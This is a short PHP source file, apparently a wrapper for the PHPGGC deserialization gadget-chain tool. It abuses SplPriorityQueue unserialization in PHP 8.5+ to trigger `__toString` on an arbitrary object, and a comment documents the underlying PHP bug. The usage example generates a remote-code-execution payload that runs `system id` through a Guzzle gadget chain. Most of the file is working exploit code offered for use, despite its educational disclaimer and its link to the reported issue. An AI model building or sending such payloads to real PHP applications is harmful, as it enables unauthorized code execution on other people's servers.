<?php

/*

About this wrapper:

This wrapper allows you to invoke the `__toString` method of an arbitrary object.

This happens because the `SplPriorityQueue` class, in its unserialization process, uses comparison. [It has been implemented incorrectly.]

We insert a string ("") and an object, the comparison invokes `__toString` method of the object. 

It is provided for educational purposes. Use it only on systems you own or are explicitly authorized to test.

This issue has already been reported to the PHP team. (https://github.com/php/php-src/issues/25884)

PoC (https://3v4l.org/kPuBH#veol)

----------------------------------------------------------------------------------------------

Implemented by: Mirhossein Rahmani (mir-hossein)

----------------------------------------------------------------------------------------------

Usage:
./phpggc [...] -w wrappers/ImmediateTostring-SplPriorityQueue.php

Example:
./phpggc guzzle/rce4 system id -w wrappers/ImmediateTostring-SplPriorityQueue.php

*/

function process_object($object)
{
  if (PHP_VERSION_ID < 80500) {
    exit("(Un)Serialization of the SplMaxHeap, SplMinHeap and SplPriorityQueue classes is supported only for PHP >= 8.5.0");
  }
  
  $pq_object = new \SplPriorityQueue();
  $pq_object->insert(null, "");
  $pq_object->insert(null, $object);
  
  return $pq_object;
}